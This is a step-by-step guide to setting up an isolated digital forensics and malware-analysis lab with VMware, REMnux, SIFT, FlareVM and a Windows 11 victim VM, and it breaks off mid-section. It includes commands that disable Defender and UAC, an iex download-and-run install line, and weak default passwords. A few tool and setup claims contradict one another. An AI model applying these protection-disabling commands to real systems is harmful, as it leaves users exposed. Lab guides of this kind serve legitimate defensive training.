# DFIR Home Lab Setup Guide
### Building a Complete Digital Forensics & Incident Response Lab on Windows
**Target System:** Windows Desktop | i9-14900KF | 128GB RAM | 4TB SSD | RTX 4070 Ti

---

## Table of Contents

1. [Overview & Architecture](#1-overview--architecture)
2. [Pre-Installation Checklist](#2-pre-installation-checklist)
3. [Phase 1 — Install VMware Workstation Pro](#3-phase-1--install-vmware-workstation-pro)
4. [Phase 2 — Configure Virtual Networks (Isolation)](#4-phase-2--configure-virtual-networks-isolation)
5. [Phase 3 — Deploy REMnux (Network Simulator)](#5-phase-3--deploy-remnux-network-simulator)
6. [Phase 4 — Deploy SIFT Workstation (Analysis VM)](#6-phase-4--deploy-sift-workstation-analysis-vm)
7. [Phase 5 — Build FlareVM (Windows Malware Analysis)](#7-phase-5--build-flarevm-windows-malware-analysis)
8. [Phase 6 — Build Victim VM (Windows 11)](#8-phase-6--build-victim-vm-windows-11)
9. [Phase 7 — Configure INetSim on REMnux](#9-phase-7--configure-inetsim-on-remnux)
10. [Phase 8 — Storage Layout & Evidence Organization](#10-phase-8--storage-layout--evidence-organization)
11. [Phase 9 — Snapshot Strategy](#11-phase-9--snapshot-strategy)
12. [Phase 10 — Tool Inventory & First Run Verification](#12-phase-10--tool-inventory--first-run-verification)
13. [Phase 11 — Practice Lab Scenarios](#13-phase-11--practice-lab-scenarios)
14. [Troubleshooting](#14-troubleshooting)
15. [Quick Reference Card](#15-quick-reference-card)

---

## 1. Overview & Architecture

### What You Are Building

A fully isolated, multi-VM forensic and malware analysis lab that allows you to:

- Detonate and analyze malware safely without risk to your host or real network
- Perform disk and memory forensics on practice images and self-generated evidence
- Simulate realistic incident response scenarios
- Practice tool chains used in real DFIR engagements

### Final VM Architecture

```
┌─────────────────────────────────────────────────────────────────┐
│                    YOUR WINDOWS DESKTOP HOST                    │
│              VMware Workstation Pro (Free)                      │
│                                                                 │
│  ┌─────────────────┐    ┌──────────────────────────────────┐   │
│  │   SIFT          │    │   ANALYSIS NETWORK (VMnet2)      │   │
│  │   Workstation   │    │   192.168.100.0/24               │   │
│  │   Ubuntu 22.04  │    │                                  │   │
│  │   8GB RAM       │◄───┤  ┌──────────┐  ┌─────────────┐  │   │
│  │   100GB Disk    │    │  │ REMnux   │  │  FlareVM    │  │   │
│  │   .100 IP       │    │  │ .1 (GW)  │  │  Win10      │  │   │
│  └─────────────────┘    │  │ 4GB RAM  │  │  16GB RAM   │  │   │
│                         │  │ 60GB     │  │  150GB      │  │   │
│  ┌─────────────────┐    │  └──────────┘  └─────────────┘  │   │
│  │   Victim VM     │    │                                  │   │
│  │   Windows 11    │    │  ┌──────────────────────────┐   │   │
│  │   8GB RAM       │◄───┤  │  Victim VM  .20           │   │   │
│  │   100GB Disk    │    │  │  Windows 11  8GB RAM      │   │   │
│  └─────────────────┘    │  └──────────────────────────┘   │   │
│                         └──────────────────────────────────┘   │
│                                                                 │
│  ┌──────────────────────────────────────────────────────────┐  │
│  │  HOST-ONLY NETWORK (VMnet1) — SIFT ↔ FlareVM artifacts  │  │
│  │  No internet, no malware network — evidence transfer only│  │
│  └──────────────────────────────────────────────────────────┘  │
└─────────────────────────────────────────────────────────────────┘
```

### VM Resource Allocation Summary

| VM | OS | RAM | Disk | Purpose |
|---|---|---|---|---|
| SIFT Workstation | Ubuntu 22.04 | 8 GB | 100 GB | Analysis workstation — Autopsy, Volatility, log2timeline |
| REMnux | Ubuntu 20.04 | 4 GB | 60 GB | Fake internet gateway — INetSim, Wireshark, Fakenet |
| FlareVM | Windows 10 | 16 GB | 150 GB | Windows malware analysis — static + dynamic |
| Victim VM | Windows 11 | 8 GB | 100 GB | Infection target for generating real forensic artifacts |
| **Total** | | **36 GB** | **410 GB** | Leaves 92GB RAM and 3.6TB free on host |

---

## 2. Pre-Installation Checklist

### Downloads — Get All of These Before Starting

Save everything to a staging folder, e.g. `D:\DFIR-Lab\Downloads\`

#### Required Software

| Software | Download URL | Notes |
|---|---|---|
| VMware Workstation Pro | https://www.vmware.com/products/desktop-hypervisor/workstation-and-fusion | Free for personal use — create a Broadcom account |
| REMnux OVA | https://remnux.org/#distro | Download the OVA file (~5GB) |
| SIFT Workstation OVA | https://www.sans.org/tools/sift-workstation/ | Free SANS account required |
| Windows 10 ISO | https://www.microsoft.com/en-us/software-download/windows10 | Use Media Creation Tool — download ISO |
| Windows 11 ISO | https://www.microsoft.com/en-us/software-download/windows11 | Direct ISO download |
| FlareVM install script | https://github.com/mandiant/flare-vm | Download the installer.ps1 from GitHub |

#### Verify BIOS Virtualization Settings (Do This First)

Before installing VMware, confirm Intel VT-x and VT-d are enabled:

1. Open **Task Manager** → **Performance** tab → **CPU**
2. Confirm **Virtualization: Enabled** is shown
3. If not shown as enabled, reboot into BIOS (DEL or F2 on most boards)
4. Enable: **Intel Virtualization Technology (VT-x)** and **Intel VT-d**
5. Save and reboot

Your i9-14900KF fully supports both — this is almost certainly already enabled.

---

## 3. Phase 1 — Install VMware Workstation Pro

### Step 1.1 — Create Broadcom Account

1. Go to https://www.broadcom.com
2. Click **Register** in the top right
3. Complete registration with a valid email
4. After verification, log in

### Step 1.2 — Download VMware Workstation Pro

1. After logging in, navigate to **Support Portal** → **Software**
2. Search for **VMware Workstation Pro**
3. Select the latest version for **Windows**
4. Download the `.exe` installer (~600MB)

### Step 1.3 — Install VMware Workstation Pro

1. Right-click the installer → **Run as Administrator**
2. Accept the license agreement
3. **Installation Path:** Accept default (`C:\Program Files (x86)\VMware\VMware Workstation`)
4. **Enhanced Keyboard Driver:** Check YES — important for VM interaction
5. **Check for product updates:** Your choice — recommend YES
6. **User Experience Improvement:** Uncheck if preferred
7. When prompted for a license key: Select **Continue without a key** for the free personal tier
8. Click **Finish** — reboot when prompted

### Step 1.4 — Post-Install Configuration

After reboot, open VMware Workstation Pro and configure global settings:

1. Go to **Edit** → **Preferences**
2. **Workspace** tab:
   - Default location for VMs: `D:\DFIR-Lab\VMs\`
   - *(Change D:\ to whatever drive has your 4TB SSD)*
3. **Memory** tab:
   - Reserved memory: Set to `65536 MB` (64GB) — this reserves RAM for VMs
   - Additional memory: Select **Allow most virtual machine memory to be swapped**
4. **Display** tab: Check **Auto-fit window** and **Auto-fit guest**
5. Click **OK**

---

## 4. Phase 2 — Configure Virtual Networks (Isolation)

This is the most critical section. Do not skip or rush this. Incorrect network configuration can expose your host or real network to malware.

### Understanding VMware Virtual Networks

VMware provides several virtual network types:

- **VMnet0** — Bridged (VM shares your physical NIC — connects to real internet/LAN) — **NEVER use for malware analysis**
- **VMnet1** — Host-only (VMs can talk to host only, no internet, no inter-VM by default)
- **VMnet8** — NAT (VMs get internet via host NAT — use ONLY for downloading tools on safe VMs)
- **VMnet2-7, VMnet9+** — Custom (you define the rules)

### Step 2.1 — Open Virtual Network Editor

1. In VMware Workstation: **Edit** → **Virtual Network Editor**
2. Click **Change Settings** (bottom right) — requires administrator approval

### Step 2.2 — Configure VMnet1 (Host-Only — Evidence Transfer)

This network is for SIFT ↔ FlareVM file transfers only. No internet. No malware routing.

1. Select **VMnet1** in the list
2. Set type to: **Host-only**
3. **Uncheck** "Connect a host virtual adapter to this network" — you do NOT want the host on this network
4. **Uncheck** "Use local DHCP service to distribute IP addresses to VMs"
5. Subnet IP: `192.168.50.0`
6. Subnet mask: `255.255.255.0`
7. Click **Apply**

### Step 2.3 — Configure VMnet2 (Isolated Analysis Network — Malware Detonation)

This is your primary malware analysis network. REMnux acts as the router/gateway. Nothing leaves this network to the real internet.

1. Click **Add Network** → Select **VMnet2** → Click **OK**
2. Set type to: **Host-only**
3. **Uncheck** "Connect a host virtual adapter to this network"
4. **Uncheck** "Use local DHCP service" — REMnux will handle DHCP manually
5. Subnet IP: `192.168.100.0`
6. Subnet mask: `255.255.255.0`
7. Click **Apply**

### Step 2.4 — Configure VMnet8 (NAT — Safe Downloads Only)

VMnet8 is the default NAT network. Leave its settings as default. This is only used temporarily on SIFT/REMnux when you need to pull down tool updates. It is **never assigned to FlareVM or Victim VM**.

1. Select **VMnet8**
2. Confirm type is **NAT**
3. Confirm DHCP is enabled
4. Note the subnet (default is usually `192.168.136.0/24`)
5. Click **Apply**

### Step 2.5 — Verify Your Network Configuration

When done, your Virtual Network Editor should show:

| Network | Type | Subnet | DHCP | Host Adapter |
|---|---|---|---|---|
| VMnet1 | Host-only | 192.168.50.0/24 | OFF | NO |
| VMnet2 | Host-only | 192.168.100.0/24 | OFF | NO |
| VMnet8 | NAT | 192.168.136.0/24 | ON | YES |

Click **OK** to close the editor.

### Step 2.6 — Windows Firewall Rule (Critical Safety Step)

Add a Windows Firewall rule to block any accidental VMnet traffic from reaching your physical adapter:

1. Open **Windows Defender Firewall with Advanced Security** (search in Start Menu)
2. Click **Outbound Rules** → **New Rule**
3. Rule type: **Custom**
4. Program: **All programs**
5. Protocol: **Any**
6. Scope — Remote IP addresses: Add `192.168.100.0/24` under **These IP addresses**
7. Action: **Block the connection**
8. Profiles: Check **Domain, Private, Public** — all three
9. Name: `DFIR-Lab-Block-MalwareNet`
10. Click **Finish**

This ensures that even if something goes wrong with VMware's isolation, Windows itself will block traffic from your malware analysis subnet.

---

## 5. Phase 3 — Deploy REMnux (Network Simulator)

REMnux is a Linux distro purpose-built for malware analysis. In your lab, it serves as the fake internet gateway — it intercepts DNS queries, responds to HTTP/HTTPS, and captures all traffic from your malware VMs.

### Step 3.1 — Import REMnux OVA

1. In VMware: **File** → **Open** → Navigate to your downloaded REMnux `.ova` file
2. Name: `REMnux-Gateway`
3. Storage path: `D:\DFIR-Lab\VMs\REMnux-Gateway\`
4. Click **Import** (will take 5-10 minutes)

### Step 3.2 — Configure REMnux VM Settings

After import, before booting:

1. Right-click REMnux → **Settings**
2. **Memory:** Set to `4096 MB`
3. **Processors:** `2` processors, `2` cores each = 4 logical cores
4. **Hard Disk:** Keep as imported (~60GB)
5. **Network Adapter 1** (existing): Change to **Custom: VMnet2** (Analysis network)
6. Click **Add** → **Network Adapter** → Set to **Custom: VMnet8** (NAT — for updates)
7. Click **OK**

REMnux now has two NICs:
- `eth0` → VMnet2 (faces the malware VMs — acts as their gateway)
- `eth1` → VMnet8 (faces the internet — for updating REMnux tools)

### Step 3.3 — First Boot and Static IP Setup

1. Start REMnux
2. Default credentials: username `remnux`, password `malware`
3. Open a terminal

Configure static IP on eth0 (the analysis network interface):

```bash
# Check interface names first
ip addr show

# Edit network config
sudo nano /etc/netplan/00-installer-config.yaml
```

Replace the file contents with:

```yaml
network:
  version: 2
  ethernets:
    eth0:
      addresses:
        - 192.168.100.1/24
      nameservers:
        addresses: [127.0.0.1]
    eth1:
      dhcp4: true
```

> **Note:** Your interface names may be `ens33`/`ens34` instead of `eth0`/`eth1`. Use whatever `ip addr show` reported.

Apply the configuration:

```bash
sudo netplan apply
ip addr show eth0
# Should now show 192.168.100.1
```

### Step 3.4 — Enable IP Forwarding

This allows REMnux to route traffic between the analysis network and... nowhere (it gets absorbed by INetSim). We still need IP forwarding enabled for the routing to work:

```bash
echo 'net.ipv4.ip_forward=1' | sudo tee -a /etc/sysctl.conf
sudo sysctl -p
```

### Step 3.5 — Install and Configure dnsmasq (DHCP for Analysis Network)

```bash
sudo apt update
sudo apt install dnsmasq -y

sudo nano /etc/dnsmasq.conf
```

Add these lines to the END of the file:

```
interface=eth0
dhcp-range=192.168.100.10,192.168.100.50,255.255.255.0,12h
dhcp-option=3,192.168.100.1
dhcp-option=6,192.168.100.1
address=/#/192.168.100.1
```

This tells dnsmasq to:
- Serve DHCP on eth0 (analysis network)
- Hand out IPs in the 192.168.100.10-50 range
- Set the gateway to REMnux (192.168.100.1)
- Resolve ALL DNS queries back to REMnux (192.168.100.1) — this is what feeds INetSim

```bash
sudo systemctl enable dnsmasq
sudo systemctl restart dnsmasq
```

### Step 3.6 — Take a Clean Snapshot

```bash
# Update REMnux tools while on VMnet8/internet
sudo apt update && sudo apt upgrade -y
remnux upgrade
```

After updates complete, shut down REMnux cleanly:

```bash
sudo shutdown now
```

In VMware, right-click **REMnux-Gateway** → **Snapshot** → **Take Snapshot**
Name: `Clean-Baseline-v1`
Description: `Fresh install, static IP configured, dnsmasq installed, pre-INetSim`

---

## 6. Phase 4 — Deploy SIFT Workstation (Analysis VM)

SIFT is SANS's Ubuntu-based forensic workstation. This is where you run Autopsy, Volatility, log2timeline, Eric Zimmerman tools (via Wine), and conduct all forensic analysis.

### Step 4.1 — Import SIFT OVA

1. **File** → **Open** → Select SIFT `.ova` file
2. Name: `SIFT-Workstation`
3. Path: `D:\DFIR-Lab\VMs\SIFT-Workstation\`
4. Import

### Step 4.2 — Configure SIFT VM Settings

1. Right-click → **Settings**
2. **Memory:** `8192 MB` (8GB — increase to 16GB if doing large memory image analysis)
3. **Processors:** `4` processors, `2` cores = 8 logical cores
4. **Hard Disk:** Expand to 150GB:
   - Click the disk entry → **Expand** → Set to `150 GB`
5. **Network Adapter:** Set to **Custom: VMnet1** (host-only evidence transfer network)
6. **Add second Network Adapter:** Set to **Custom: VMnet8** (NAT — for tool updates when needed)
7. **Display:** Enable **Accelerate 3D graphics** (uses your RTX 4070 Ti)
8. Click **OK**

### Step 4.3 — First Boot and Configuration

Default credentials: username `sansforensics`, password `forensics`

```bash
# Update SIFT
sudo apt update && sudo apt upgrade -y
sudo sift upgrade

# Set a strong password
passwd
```

### Step 4.4 — Create Evidence Mount Points

```bash
sudo mkdir -p /mnt/evidence/disk-images
sudo mkdir -p /mnt/evidence/memory-dumps
sudo mkdir -p /mnt/evidence/case-files
sudo chown -R sansforensics:sansforensics /mnt/evidence
```

### Step 4.5 — Install Additional Tools

```bash
# Install VMware Tools for clipboard/file sharing
sudo apt install open-vm-tools open-vm-tools-desktop -y

# Install Volatility 3
pip3 install volatility3 --break-system-packages
echo 'export PATH="$HOME/.local/bin:$PATH"' >> ~/.bashrc
source ~/.bashrc
vol3 -h

# Install Plaso (super-timeline)
pip3 install plaso --break-system-packages

# Install CyberChef locally
mkdir -p ~/tools/CyberChef
cd ~/tools/CyberChef
wget https://github.com/gchq/CyberChef/releases/download/v10.19.4/CyberChef_v10.19.4.zip
unzip CyberChef_v10.19.4.zip
```

**Note**: Eric Zimmerman Tools are Windows .NET binaries and will be installed on the Windows analysis VM in a later phase.

### Step 4.6 — Configure Shared Folder for Evidence Transfer

In VMware with SIFT powered off:
1. Right-click → **Settings** → **Options** tab → **Shared Folders**
2. Click **Add**
3. Host path: `D:\DFIR-Lab\Evidence\`
4. Name: `lab-evidence`
5. Enable: **Always enabled**
6. Click **OK**

In SIFT (after boot):
```bash
# Shared folder appears at:
ls /mnt/hgfs/lab-evidence
```

### Step 4.7 — Snapshot

Shut down SIFT cleanly, then:

Right-click → **Snapshot** → **Take Snapshot**
Name: `Clean-Baseline-v1`

---

## 7. Phase 5 — Build FlareVM (Windows Malware Analysis)

FlareVM is Mandiant/FLARE team's Windows-based malware analysis environment. It installs automatically via a PowerShell script on top of a clean Windows 10 installation.

### Step 5.1 — Create Windows 10 VM

1. **File** → **New Virtual Machine**
2. Select **Custom (advanced)** → Next
3. Hardware compatibility: **Workstation 17.x** → Next
4. Install from: **Installer disc image file (ISO)** → Browse to your Windows 10 ISO
5. Windows product key: Leave blank (will activate later or run without activation)
6. Guest OS: **Microsoft Windows** → **Windows 10 x64**
7. VM Name: `FlareVM-Win10`
8. Location: `D:\DFIR-Lab\VMs\FlareVM-Win10\`
9. Processors: `4` processors, `2` cores per = 8 logical
10. Memory: `16384 MB` (16GB)
11. Network: Select **Custom: VMnet1** (we'll add VMnet2 later — install on isolated net first)
12. I/O Controller: **LSI Logic SAS**
13. Disk type: **NVMe**
14. Create new disk: `150 GB` — **Store as single file**
15. Click **Finish**

### Step 5.2 — Install Windows 10

1. Start the VM — it will boot from the ISO
2. Click through Windows Setup
3. When asked for a product key: **I don't have a product key**
4. Edition: **Windows 10 Pro**
5. Custom install (not upgrade)
6. Select the unallocated disk → Next
7. Complete installation — set username: `analyst`, no password for lab convenience (or set a simple one)
8. **Privacy settings:** Turn everything OFF
9. Skip Cortana setup
10. Wait for desktop to appear

### Step 5.3 — Install VMware Tools

1. In VMware menu: **VM** → **Install VMware Tools**
2. Inside the Windows VM, open **File Explorer**
3. Double-click the **DVD Drive (D:)** that appears
4. Run **setup64.exe**
5. Click through the installer (accept all defaults)
6. **Reboot** when prompted

After reboot, copy/paste between host and VM will work.

### Step 5.4 — Pre-FlareVM Configuration

#### Part A: PowerShell Configuration

**Right-click the Start menu → Windows PowerShell (Admin)**

```powershell
# Enable PowerShell script execution
Set-ExecutionPolicy Unrestricted -Force

# Disable Windows Update (prevent interruptions during install)
Stop-Service -Name wuauserv -Force
Set-Service -Name wuauserv -StartupType Disabled

# Disable UAC (User Account Control)
New-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" -Name EnableLUA -Value 0 -PropertyType DWORD -Force
```

#### Part B: Disable Windows Defender via Group Policy

1. Press **Windows Key + R**
2. Type `gpedit.msc` and press **Enter**
3. Navigate to: **Computer Configuration** → **Administrative Templates** → **Windows Components** → **Windows Defender Antivirus**
4. Double-click **Turn off Windows Defender Antivirus**
5. Select **Enabled**
6. Click **Apply** → **OK**
7. Also navigate to: **Windows Defender Antivirus** → **Real-time Protection**
8. Double-click **Turn off real-time protection**
9. Select **Enabled**
10. Click **Apply** → **OK**
11. Close Group Policy Editor

#### Part C: Apply Registry Settings and Reboot

**Back in PowerShell (Admin):**

```powershell
# Force registry update from Group Policy
gpupdate /force

# Additional Defender disables via PowerShell
Set-MpPreference -DisableRealtimeMonitoring $true
Set-MpPreference -DisableBehaviorMonitoring $true
Set-MpPreference -DisableIOAVProtection $true
Set-MpPreference -DisableScriptScanning $true

# Reboot to apply all changes
Restart-Computer -Force
```

Wait for the VM to reboot.

### Step 5.5 — Install Malware Analysis Tools

**Note**: FlareVM automated installation is currently broken due to MyGet repository issues. We'll manually install key tools via Chocolatey instead.

**Open PowerShell as Administrator**

```powershell
# Install core malware analysis tools
choco install -y `
  x64dbg `
  ghidra `
  pestudio `
  processhacker `
  wireshark `
  python3 `
  git `
  vscode `
  7zip `
  notepadplusplus `
  sysinternals `
  dnspy `
  ilspy `
  hxd `
  windbg

# Install Python packages for malware analysis
pip3 install volatility3 pefile yara-python

# Download additional tools manually
New-Item -Path "C:\Tools" -ItemType Directory -Force

# Download DIE (Detect It Easy)
Invoke-WebRequest -Uri "https://github.com/horsicq/DIE-engine/releases/latest/download/die_win64_portable.zip" -OutFile "C:\Tools\die.zip"
Expand-Archive -Path "C:\Tools\die.zip" -DestinationPath "C:\Tools\DIE" -Force

# Download FLOSS
Invoke-WebRequest -Uri "https://github.com/mandiant/flare-floss/releases/latest/download/floss-v3.1.0-windows.zip" -OutFile "C:\Tools\floss.zip"
Expand-Archive -Path "C:\Tools\floss.zip" -DestinationPath "C:\Tools\FLOSS" -Force

# Add Tools to PATH
[Environment]::SetEnvironmentVariable("Path", $env:Path + ";C:\Tools\DIE;C:\Tools\FLOSS", [EnvironmentVariableTarget]::Machine)

Write-Host "[+] Tool installation complete!" -ForegroundColor Green
```

**Installation takes 15-30 minutes.** Let it complete.

### Step 5.6 — Switch to Isolated Network

After tool installation is complete:

1. In VMware, right-click FlareVM → **Settings** → **Network Adapter**
2. Change to **Custom: VMnet2** (Analysis network)
3. This VM now ONLY communicates on the isolated analysis network via REMnux

Verify in the VM:
```powershell
ipconfig
# Should show 192.168.100.x address (assigned by REMnux dnsmasq)
# Default gateway should be 192.168.100.1 (REMnux)
```

### Step 5.7 — Key Tools Installed by FlareVM

After installation, verify these are present:

| Category | Tools |
|---|---|
| Static Analysis | pestudio, DIE (Detect-It-Easy), FLOSS, Capa, CFF Explorer |
| Dynamic Analysis | x64dbg, x32dbg, OllyDbg, Process Monitor, Process Hacker |
| Network Analysis | Wireshark, Fakenet-NG, NetworkMiner |
| Disassembly/RE | Ghidra, Binary Ninja (free), IDA Free |
| Office/Script | olevba, maldoc tools, oledump |
| Utilities | 7-Zip, HxD hex editor, Notepad++, SysinternalsSuite |

### Step 5.8 — Snapshot

Shut down cleanly. Take snapshot:
Name: `Clean-Baseline-v1`
Description: `FlareVM full install complete, network set to VMnet2`

---

## 8. Phase 6 — Build Victim VM (Windows 11)

This VM is your sacrificial Windows 11 machine. You infect it, generate forensic artifacts, then analyze the results on SIFT.

### Step 8.1 — Create Windows 11 VM

1. **File** → **New Virtual Machine** → **Custom (advanced)**
2. ISO: Windows 11 ISO
3. Guest OS: **Windows 11 x64**
4. Name: `Victim-Win11`
5. Location: `D:\DFIR-Lab\VMs\Victim-Win11\`
6. Processors: `2` processors, `2` cores = 4 logical
7. Memory: `8192 MB`
8. Network: **Custom: VMnet2** (analysis network only)
9. Disk: `100 GB`, single file

### Step 8.2 — Bypass Windows 11 TPM Requirement

Windows 11 requires TPM 2.0. VMware can emulate this:

1. Before first boot, open the VM's `.vmx` file in a text editor
   - Location: `D:\DFIR-Lab\VMs\Victim-Win11\Victim-Win11.vmx`
2. Add these lines at the bottom:

```
managedvm.autoAddVTPM = "software"
```

3. Save the file
4. Now boot the VM — Windows 11 setup will proceed normally

### Step 8.3 — Install Windows 11 (Minimal Setup)

1. Click through setup
2. At Microsoft account prompt: Click **Sign-in options** → **Domain join instead** (creates local account)
3. Username: `victim-user`
4. Password: `Password123` (simple — this is a lab VM)
5. Skip all optional setup
6. **Disable all privacy/telemetry options**

### Step 8.4 — Prepare for Forensic Use

```powershell
# Run as Administrator in the victim VM

# Disable Windows Defender (so malware samples actually run)
Set-MpPreference -DisableRealtimeMonitoring $true

# Enable Windows event logging (more forensic artifacts)
wevtutil sl Security /ms:1073741824
wevtutil sl System /ms:1073741824
wevtutil sl Application /ms:1073741824

# Enable PowerShell script block logging (great for forensics practice)
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" /v EnableScriptBlockLogging /t REG_DWORD /d 1 /f

# Enable command line process auditing
auditpol /set /subcategory:"Process Creation" /success:enable /failure:enable
```

### Step 8.5 — Install Vulnerable Software (Practice Targets)

For realistic scenarios, install some intentionally outdated/vulnerable software:

```powershell
# Install Chocolatey first
Set-ExecutionPolicy Bypass -Scope Process -Force
[System.Net.ServicePointManager]::SecurityProtocol = [System.Net.ServicePointManager]::SecurityProtocol -bor 3072
iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))

# Install some common software (use specific older versions for vuln practice)
choco install firefox -y
choco install vlc -y
choco install 7zip -y
```


### Step 8.6 — Snapshot

This snapshot is critically important — you will revert to this constantly:

Shut down cleanly. Snapshot:
Name: `Clean-Baseline-v1`
Description: `Fresh Win11, defender disabled, logging enabled, pre-infection`

---

## 9. Phase 7 — Configure INetSim on REMnux

INetSim (Internet Services Simulation Suite) makes REMnux pretend to be the entire internet. When malware tries to beacon home, call C2, download payloads, or do DNS lookups — INetSim answers everything and logs it all.

### Step 9.1 — Start REMnux and Install INetSim

Boot REMnux. INetSim is pre-installed. Verify:

```bash
inetsim --version
```

### Step 9.2 — Configure INetSim

```bash
sudo nano /etc/inetsim/inetsim.conf
```

Find and uncomment/set these values:

```ini
# Bind INetSim to the REMnux analysis interface
service_bind_address    192.168.100.1

# DNS configuration — resolve everything to REMnux
dns_bind_port           53
dns_default_ip          192.168.100.1
dns_default_ttl         1200

# HTTP/HTTPS — respond to all requests
http_bind_port          80
https_bind_port         443
http_version            HTTP/1.1

# SMTP — capture outbound email
smtp_bind_port          25
pop3_bind_port          110

# FTP — capture FTP activity
ftp_bind_port           21

# Log directory
logdir                  /var/log/inetsim
```

### Step 9.3 — Create INetSim Start Script

```bash
nano ~/start-analysis.sh
```

```bash
#!/bin/bash
echo "[*] Starting DFIR Analysis Environment..."

# Start INetSim
sudo inetsim --log-dir /var/log/inetsim --report-dir /var/log/inetsim/reports &
sleep 2

# Start Wireshark capture on analysis interface
sudo tcpdump -i eth0 -w /home/remnux/captures/$(date +%Y%m%d-%H%M%S)-capture.pcap &
echo "[*] tcpdump capturing on eth0..."

echo "[+] Analysis environment ready."
echo "[+] INetSim logs: /var/log/inetsim"
echo "[+] Packet capture: /home/remnux/captures/"
```

```bash
chmod +x ~/start-analysis.sh
mkdir -p ~/captures
```

### Step 9.4 — Test the Full Network Chain

With REMnux running and INetSim started, boot your Victim VM and test:

On the Victim VM (Windows 11):
```powershell
# Check IP (should be 192.168.100.x)
ipconfig

# Test DNS (should resolve to 192.168.100.1)
nslookup google.com
# Expected: returns 192.168.100.1

# Test HTTP (should get INetSim's fake page)
curl http://example.com
# Expected: returns INetSim's default HTML page
```

If DNS resolves to 192.168.100.1 and HTTP returns a fake response — **your isolation is working correctly.**

### Step 9.5 — Verify Nothing Reaches the Real Internet

On your **Windows host** (not any VM), open a command prompt:

```cmd
ping 192.168.100.1
# Should FAIL (Windows firewall rule you set in Phase 2 blocks this)
```

If the ping fails — your host is isolated from the analysis network. If it succeeds, revisit Step 2.6.

---

## 10. Phase 8 — Storage Layout & Evidence Organization

### Recommended Folder Structure

Create this structure on your 4TB SSD:

```
D:\DFIR-Lab\
├── Downloads\              ← Installers, ISOs (staging area)
│
├── VMs\                    ← VMware VM files
│   ├── SIFT-Workstation\
│   ├── REMnux-Gateway\
│   ├── FlareVM-Win10\
│   └── Victim-Win11\
│
├── Evidence\               ← Shared folder mapped to SIFT
│   ├── Disk-Images\        ← .dd, .E01, .vmdk files
│   │   ├── Practice\       ← NIST CFReDS, CyberDefenders downloads
│   │   └── Self-Generated\ ← Snapshots/exports from Victim VM
│   ├── Memory-Dumps\       ← .mem, .raw, .vmem files
│   │   ├── Practice\       ← MemLabs challenge files
│   │   └── Self-Generated\ ← Memory dumps from running VMs
│   └── PCAP\               ← Packet captures from REMnux
│
├── Malware-Samples\        ← LOCKED DOWN — password-protected zips only
│   ├── README.txt          ← "All files are password: infected"
│   └── Samples\
│
├── Cases\                  ← Your analysis notes and reports
│   ├── Template\           ← Blank case template
│   └── Case-YYYYMMDD-XXX\  ← Individual case folders
│       ├── Notes.md
│       ├── Timeline.csv
│       ├── IOCs.txt
│       └── Report.docx
│
└── Tools\                  ← Windows-side tools (not in VMs)
    ├── FTK-Imager\
    ├── EZTools\             ← Eric Zimmerman tools (Windows-native)
    └── Volatility\         ← Standalone if needed
```

### Setting Up Windows-Side Tools

Some tools are best run natively on Windows (Eric Zimmerman tools especially):

```powershell
# Download EZTools to D:\DFIR-Lab\Tools\EZTools\
# https://ericzimmerman.github.io/#!index.md
# Download "Get-ZimmermanTools.zip" — runs a downloader script

cd D:\DFIR-Lab\Tools\EZTools
.\Get-ZimmermanTools.ps1 -Dest D:\DFIR-Lab\Tools\EZTools
```

---

## 11. Phase 9 — Snapshot Strategy

Proper snapshot discipline is what separates a functional lab from a chaotic one.

### The Golden Rule

**Always revert to a clean snapshot before each new analysis session.**

### Snapshot Naming Convention

Use this format for all snapshots:

```
[VM]-[State]-[Date]-[Notes]

Examples:
Victim-Win11-Clean-Baseline-v1
Victim-Win11-Post-Infection-Emotet-20240315
FlareVM-Clean-Baseline-v1
SIFT-Workstation-Clean-Baseline-v1
```

### Snapshot Workflow for Each Analysis Session

**Before starting:**
1. Revert Victim VM to `Clean-Baseline-v1`
2. Revert FlareVM to `Clean-Baseline-v1`
3. Boot REMnux → run `~/start-analysis.sh`

**During analysis:**
4. Take intermediate snapshots at key moments:
   - Before running a sample: `Victim-PreExecution-[SampleName]`
   - After initial execution: `Victim-PostExecution-5min-[SampleName]`
   - After full dwell time: `Victim-PostExecution-30min-[SampleName]`

**After analysis:**
5. Export memory dump from Victim VM (see below)
6. Export disk image from Victim VM (see below)
7. Stop INetSim, save PCAP and logs
8. Move all artifacts to `D:\DFIR-Lab\Evidence\`

### Exporting Memory Dump from VMware VM

While the Victim VM is running (suspended or live):

```powershell
# On the HOST in PowerShell — locate the .vmem file
# VMware automatically creates .vmem files when a VM is suspended

# OR use vmrun to dump memory:
# Path to vmrun: C:\Program Files (x86)\VMware\VMware Workstation\vmrun.exe

& "C:\Program Files (x86)\VMware\VMware Workstation\vmrun.exe" -T ws suspend "D:\DFIR-Lab\VMs\Victim-Win11\Victim-Win11.vmx"

# After suspend, copy the .vmem file:
Copy-Item "D:\DFIR-Lab\VMs\Victim-Win11\Victim-Win11.vmem" "D:\DFIR-Lab\Evidence\Memory-Dumps\Self-Generated\Victim-Win11-$(Get-Date -Format 'yyyyMMdd-HHmm').vmem"
```

### Creating a Disk Image from a VM

On SIFT (best practice — forensic acquisition):

```bash
# If the Victim VM disk is accessible via shared folder or network:
sudo dcfldd if=/path/to/Victim-Win11.vmdk of=/mnt/evidence/disk-images/self-generated/victim-disk-$(date +%Y%m%d).dd hash=sha256 hashlog=/mnt/evidence/disk-images/self-generated/victim-disk-$(date +%Y%m%d).sha256

# OR mount the VMDK directly on SIFT:
sudo vmware-mount /mnt/hgfs/lab-evidence/Victim-Win11.vmdk /mnt/evidence/victim-disk/
```

---

## 12. Phase 10 — Tool Inventory & First Run Verification

Run through these checks to verify your lab is functional before starting training.

### SIFT Workstation Verification

SSH into SIFT or open a terminal:

```bash
# Disk Forensics
autopsy &                          # Should open browser GUI
fls --help                         # Sleuth Kit file listing
mmls --help                        # Partition table parser
blkcat --help                      # Block data extractor

# Memory Forensics
vol -h                             # Volatility 3
vol --info | grep windows          # List Windows plugins

# Timeline
log2timeline.py --help             # Plaso super-timeline
psort.py --help                    # Plaso output processor

# Network
tshark --version                   # Wireshark CLI
tcpdump --version

# Registry Analysis (Linux-native)
reglookup --help                   # Registry parser
regripper --help                   # Registry analysis
```

**Autopsy Troubleshooting:**

If you get `Insecure directory in $ENV{PATH}` error:
```bash
# Remove Perl taint mode flag
